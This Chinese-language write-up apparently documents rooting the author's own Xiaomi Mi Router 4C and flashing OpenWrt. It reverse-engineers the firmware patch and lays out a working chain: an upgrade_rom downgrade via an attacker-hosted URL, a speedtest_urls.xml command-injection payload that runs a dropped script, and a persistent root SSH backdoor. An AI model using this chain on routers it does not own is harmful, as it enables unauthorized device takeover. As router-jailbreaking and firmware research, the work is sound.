# 小米路由器 4C (R4CM) 从 2.14.502 攻克到 OpenWrt 全记录

> 一台固件已修补全部已知漏洞的小米路由器 4C（固件 2.14.502），如何一步步拿到 root，
> 并最终刷入 OpenWrt 24.10.8 的完整技术记录。
>
> 本文档仅记录对自有设备的操作过程，供安全研究与固件分析参考。

---

## 结果一览

| 项目 | 结果 |
|---|---|
| 目标设备 | Xiaomi Mi Router 4C（型号 R4CM，MT7628AN，64MB RAM / 16MB SPI Flash） |
| 初始固件 | 2.14.502（2024-02-21 发布，全部公开 exploit 已修补） |
| 中间状态 | 降级至 2.14.80（2021 年代固件），root + 永久 SSH (root/root) |
| 最终状态 | OpenWrt 24.10.8 (r29233)，LuCI + SSH 可用，内核 6.6.144 |
| 攻击机 | macOS (Apple Silicon)，双网卡（WAN 侧 192.168.18.163 / 路由器 LAN 侧 192.168.31.235） |

---

## 阶段总览

| # | 阶段 | 关键动作 | 结论 |
|---|---|---|---|
| 0 | 工具链修复 | 源码编译 ssh2-python，修复 Linux rpath 在 macOS 失效问题 | venv 可用 |
| 1 | 黑盒诊断 | 探测 c_upload / netspeed / 全部 API 面 | 未认证通道已死；stok 认证下接口仍在但内容被过滤 |
| 2 | 固件获取 | 官方 CDN 被网络阻断 → archive.org / GitHub 镜像 | 拿到 2.14.500 / 3.0.23 INT / 2.14.80 / 2.14.502 四份官方包 |
| 3 | 固件逆向 | Jinzear 破解小米自研 Fate/Z 加密 Lua，解包全部控制器源码 | 补丁真身暴露：XQBackup 三重锁 |
| 4 | 降级 | 逆向 `upgrade_rom` 发现无版本校验的 URL 升级通道 | 自建 HTTP 服务 → 路由器自下载并刷入 2.14.80 |
| 5 | 提权 | 2.14.80 旧版 `c_upload` 任意解包 + `download_speedtest` 命令注入 | root + 永久 SSH (port 22) |
| 6 | 刷机 | 校验 EN25QH128 闪存兼容性后 `mtd -r write OS1` | OpenWrt 24.10.8 上线 |

---

## 阶段 0：工具链修复（macOS 特有问题）

XMiR-Patcher 依赖 `ssh2-python`，而 Python 3.13 + macOS 没有预编译包，且安装后崩溃：

```bash
# 1) 安装编译依赖
brew install cmake
export OPENSSL_ROOT_DIR=/opt/homebrew/opt/openssl@3

# 2) 在项目 venv 中编译安装
pip install -r requirements.txt -i https://pypi.tuna.tsinghua.edu.cn/simple

# 3) 修复 macOS 不识别 Linux rpath 的 bug
#    编译产物 rpath 为 $ORIGIN（Linux 变量），macOS dyld 当成字面目录
#    导致 dlopen 失败: Library not loaded: @rpath/libssh2.1.dylib
cd venv/lib/python3.13/site-packages/ssh2
for f in *.so; do
  install_name_tool -delete_rpath '$ORIGIN/.' "$f" 2>/dev/null
  install_name_tool -delete_rpath '$ORIGIN/.' "$f" 2>/dev/null
  install_name_tool -add_rpath /opt/homebrew/opt/libssh2/lib "$f" 2>/dev/null
  codesign -f -s - "$f"
done
```

---

## 阶段 1：黑盒诊断 —— 2.14.502 上还剩下什么

### 1.1 设备指纹

```bash
curl -s http://192.168.31.1/cgi-bin/luci/web | grep -oE "hardware = '[^']*'|romVersion: '[^']*'"
# => hardware = 'r4cm'  romVersion: '2.14.502'
```

### 1.2 原版 exploit 链的死亡确认

| 接口 | 未认证结果 | 结论 |
|---|---|---|
| `POST /api/misystem/c_upload` | 404 | 未认证上传通道已移除 |
| `GET /api/xqnetdetect/netspeed` | "No page is registered" | 未认证触发通道已移除 |
| 携带 stok 后 `c_upload` | 200 + `{"code":1629,"msg":"解压失败"}` | **接口在认证路由下仍存在**，但内容被过滤 |
| 携带 stok 后 `netspeed` | 200 + `{"download":0}` | 处理函数在，但注入不执行 |

### 1.3 全部 API 面排查（395 个端点）

- 存活：`xqdatacenter/request`、`topo_graph`、`arn_switch`、`set_wifi`、`diag_set_paras` 等 30 个
- 逐个注入测试（`arn_switch`/`start_binding`/`set_wifi ssid`/`set_sys_time`/`topo_graph mac`/`diag_set_paras` 字段）→ **全部无命令执行**
- `xqdatacenter` 隧道可用（返回 `api not exists` 而非 500），枚举 api 编号空间 0-1600，发现 plugincenter 601-610，但 611/612/613（pluginSSH）在此构建中不存在

### 1.4 关键判定工具（无回连信标）

路由器在 WAN 侧防火墙阻断回连时，用**本机状态 oracle**判定执行：

```bash
# 注入命令改为修改路由器自身状态，再通过 API 读回
uci set misystem.router_name=HITX1; uci commit misystem
# 然后 GET /api/misystem/router_info 看 name 是否变化
```

---

## 阶段 2：固件获取（官方 CDN 被阻断时）

| 来源 | 产物 |
|---|---|
| web.archive.org 快照 | `miwifi_r4cm_all_0ab4e_2.14.500.bin`（CN, MD5 85be3d18…） |
| github.com/bakabtw/miwifi_r4cm_firmware | `miwifi_r4cm_firmware_c6fa8_3.0.23_INT.bin` |
| 官方 CDN（网络恢复窗口） | `miwifi_r4cm_firmware_cb838_2.14.80.bin`（MD5 34a3a7f1bdb395d97310a2fa48ccb838）<br>`miwifi_r4cm_firmware_ebc4e_2.14.502.bin`（MD5 0ac64c5efb88ed9a98c1b62b92febc4e） |

官方 CDN 直链模式：

```
https://cdn.cnbj1.fds.api.mi-img.com/xiaoqiang/rom/r4cm/<文件名>
https://bigota.miwifi.com/xiaoqiang/rom/r4cm/<文件名>
```

---

## 阶段 3：固件逆向 —— 补丁真身

### 3.1 解包

```bash
# 定位 squashfs 魔数（hsqs），dd 出镜像后用 unsquashfs 解包
python3 -c "data=open('fw.bin','rb').read(); i=data.find(b'hsqs'); open('rootfs.sqfs','wb').write(data[i:])"
unsquashfs -f -d rootfs rootfs.sqfs
```

### 3.2 破解 Fate/Z 加密 Lua

小米控制器 Lua 全部为自研 Fate/Z 字节码（魔数 `\x1bFate/Z\x1b`，字符串 XOR 加密 + 操作码重排）。
使用 [Jinzear](https://github.com/0pepsi/Jinzear) 批量反编译：

```bash
python3 jinzear.py -d -o out.lua /path/to/rootfs/usr/lib/lua/luci/controller/api/misystem.lua
```

### 3.3 补丁解剖：XQBackup 三重锁（2.14.502 vs 2.14.500）

2.14.502 的 `cUpload/extract` 在解包前做了三重校验：

```lua
-- 1) 解包目录限制在子目录
TMP_TARGET_DIR = "bkcfg_tmp"          -- 上传文件保存到 /tmp/bkcfg_tmp/
-- 2) tar 成员白名单：只允许 .des / .mbu 结尾
os.execute("tar -tzvf <file> | grep -v '\\.des$' | grep -v '\\.mbu$' >/dev/null 2>&1")
-- 3) 拒绝符号链接成员
os.execute("tar -tzvf <file> | grep ^l >/dev/null 2>&1")
```

我们的 `speedtest_urls.xml` 永远进不了 `/tmp` 根 → **任意文件解包原语在 2.14.502 已失效**。
而 2.14.500/2.14.80 的旧版实现仅为：

```lua
os.execute("cd /tmp; tar -xzf " .. file)
```

→ 直接解包到 `/tmp` 根，任意文件写入。

### 3.4 触发器链确认（download_speedtest）

`/usr/bin/download_speedtest` 是 Lua 脚本，逻辑：

```lua
cfg.tmp_speedtest_xml = "/tmp/speedtest_urls.xml"
-- 若该文件存在则优先读取；解析 <item url="..."/> 后逐条执行：
os.execute('for i in $(seq '.. cfg.nr/cfg.nc ..'); do wget '.. url ..' -q -O /dev/null; done')
```

URL 字符串直接进 `os.execute` → **命令注入点**。`netspeed` API → `downloadSpeedTest()` → `execl("/usr/bin/download_speedtest")` 即为触发通道。

---

## 阶段 4：降级 —— upgrade_rom 的 URL 通道

### 4.1 逆向结论（2.14.502 源码，无任何版本比对）

```lua
-- xqsystem.lua upgradeRom
forkExec("/usr/sbin/crontab_rom.sh '<url>' '<hash>' '<filesize>'")
    → checkupgrade.lua:
        syncDownload(url)      -- 下载地址由请求方提供
        hash == fullHash       -- 完整哈希由请求方提供
        verifyImage()          -- 官方签名校验（官方旧包天然合法）
        flash.sh               -- 刷入
```

### 4.2 操作步骤

```bash
# 攻击机：起 HTTP 服务（注意绑在路由器 LAN 侧网卡 IP）
python3 -m http.server 8123 --bind 0.0.0.0
# 固件放于 <http_root>/firmware/miwifi_r4cm_firmware_cb838_2.14.80.bin

# 登录获取 stok（见 scripts/reboot_relogin.py）
# 触发 URL 升级
curl -s -X POST "http://192.168.31.1/cgi-bin/luci/;stok=<STOK>/api/xqsystem/upgrade_rom" \
  --data-urlencode "url=http://192.168.31.235:8123/firmware/miwifi_r4cm_firmware_cb838_2.14.80.bin" \
  --data-urlencode "hash=34a3a7f1bdb395d97310a2fa48ccb838" \
  --data-urlencode "filesize=10486712" \
  --data-urlencode "needpermission=1"

# 轮询升级状态（3=下载中, 5=校验刷入, 11=完成）→ 路由器自动重启
curl -s "http://192.168.31.1/cgi-bin/luci/;stok=<STOK>/api/xqsystem/upgrade_status"
```

刷入成功后 `fac_info` 显示 `"version":"2.14.80"`。

---

## 阶段 5：提权 —— 旧链复活

### 5.1 payload 结构（XMiR-Patcher 原生格式）

- `dropbearmulti_mips`（mipsel, LSB）gzip 压缩后切 90KB 分块
- 每块单独打包 tar.gz：`dropbearmulti_N`
- 最后一块附带：`speedtest_urls.xml`（含注入行）、`exp10it.sh`、dropbear 配置文件
- `speedtest_urls.xml` 注入行：

```xml
<item url="http://192.168.31.1 -q -O /dev/null; sh /tmp/exp10it.sh; exit; wget http://192.168.31.1 "/>
```

### 5.2 执行链

```
POST c_upload (xN)  →  /tmp 解包落地全部文件
GET  netspeed       →  download_speedtest 读 /tmp/speedtest_urls.xml
                    →  os.execute(wget ...; sh /tmp/exp10it.sh; ...)
                    →  exp10it.sh: 拼装 dropbearmulti → 生成密钥 → 监听 122
                    →  永久化: /etc/dropbear/ + init.d + rc.d 启动链
```

脚本见 `scripts/exploit_stok.py`（需替换占位符）。

### 5.3 验证

```bash
nc -zv 192.168.31.1 122 && ssh -p 122 root@192.168.31.1   # 密码 root
# 永久 SSH（重启不失效）
ssh root@192.168.31.1   # port 22
```

### 5.4 防回炉

```bash
# 清掉 OTA 定时任务（备份 root.bak）
grep -v -iE 'checkupgrade|ota|upgrade' /etc/crontabs/root > /tmp/ct && mv /tmp/ct /etc/crontabs/root
nvram set ssh_en=1 && nvram commit
```

---

## 阶段 6：刷 OpenWrt

### 6.1 兼容性检查（必做）

```bash
dmesg | grep -iE 'spi|flash|en25|gd25|w25'
# EN25QH128(1c 7018) → 正常可刷
# 若为 EN25QX128A 则不可刷（OpenWrt wiki 已知问题，会变砖）
```

### 6.2 镜像与刷写

```bash
# 官方镜像（MT7628 目标：ramips/mt76x8）
# https://downloads.openwrt.org/releases/24.10.8/targets/ramips/mt76x8/
#   openwrt-24.10.8-ramips-mt76x8-xiaomi_mi-router-4c-squashfs-sysupgrade.bin
# sha256: 9faf0e32b6a01509dde5c292f90394b0fd394f11c0966b00276aaee0a04afbe7

wget http://<ATTACKER_LAN_IP>:8123/firmware/openwrt-...-sysupgrade.bin -O /tmp/openwrt.bin
md5sum /tmp/openwrt.bin            # 与本地值比对
mtd -r write /tmp/openwrt.bin OS1  # 刷入 mtd7 (OS1)，自动重启
```

### 6.3 刷后状态

```
OpenWrt 24.10.8 / kernel 6.6.144 / MT7628AN
LAN: 192.168.1.1 (br-lan, eth0.1)   WAN: eth0.2 (DHCP)
LuCI: http://192.168.1.1   SSH: root (首次空密码, 已设置)
无线 radio0 (2.4G) 默认关闭，需在 LuCI 中启用
```

### 6.4 单网口注意

4C 只有一个物理网口：
- 当 AP/交换机：保持 LAN 配置，关闭 LAN DHCP，上游线接网口
- 当主路由：交换机设置里把 VLAN2 对应端口设为 untagged，VLAN1 端口关闭

---

## 回滚（回到小米原厂）

```bash
# 在 OpenWrt 内
wget http://<ATTACKER_LAN_IP>:8123/firmware/miwifi_r4cm_firmware_cb838_2.14.80.bin -O /tmp/stock.bin
cat /proc/mtd                     # 确认 firmware 分区名
mtd -r write /tmp/stock.bin firmware
```

或使用小米官方修复工具 + 官方 ROM 包（TFTP 救砖流程）。

---

## 用到的系统与工具

详见 [docs/systems.md](docs/systems.md)。

| 类别 | 项目 |
|---|---|
| 主机 | macOS (Apple Silicon)，Python 3.13 venv |
| 破解框架 | [XMiR-Patcher](https://github.com/longzheng268/Xiaomi-Router-patcher) fork |
| SSH 库 | ssh2-python（源码编译 + rpath 修复） |
| 固件逆向 | [Jinzear](https://github.com/0pepsi/Jinzear)（Fate/Z Lua 反编译）、unsquashfs、binwalk 思路 |
| 固件源 | 官方 CDN、web.archive.org、GitHub 镜像 |
| 固件镜像 | OpenWrt 24.10.8 (ramips/mt76x8)，清华镜像站 |
| 目标系统 | MiWiFi 2.14.502 / 2.14.80 (MT7628AN, mipsel) |
| 载荷 | dropbearmulti / busybox（mipsel），XMiR-Patcher data/payload |

---

## 已知限制

1. 2.14.502 的补丁（XQBackup 三重锁）使一切 exploit 层面攻击失效，降级是唯一路径
2. 官方 CDN 存在网络可达性波动，需准备 archive.org 等备用源
3. 4C 仅 16MB flash，OpenWrt overlay 可用空间约 8.8MB
4. 无线仅 2.4G（MT7628AN 内置），无 5G

---

## 参考

- [OpenWrt: Xiaomi Mi Router 4C](https://openwrt.org/toh/xiaomi/xiaomi_mi_router_4c)
- [XMiR-Patcher](https://github.com/longzheng268/Xiaomi-Router-patcher)
- [Jinzear – Fate/Z Lua decompiler](https://github.com/0pepsi/Jinzear)
- [OpenWRTInvasion](https://github.com/acecilia/OpenWRTInvasion)
- [小米官方老固件存档](https://mirom.ezbox.idv.tw/en/miwifi)

---

*记录整理：2026-12 · 仅对自有设备操作*
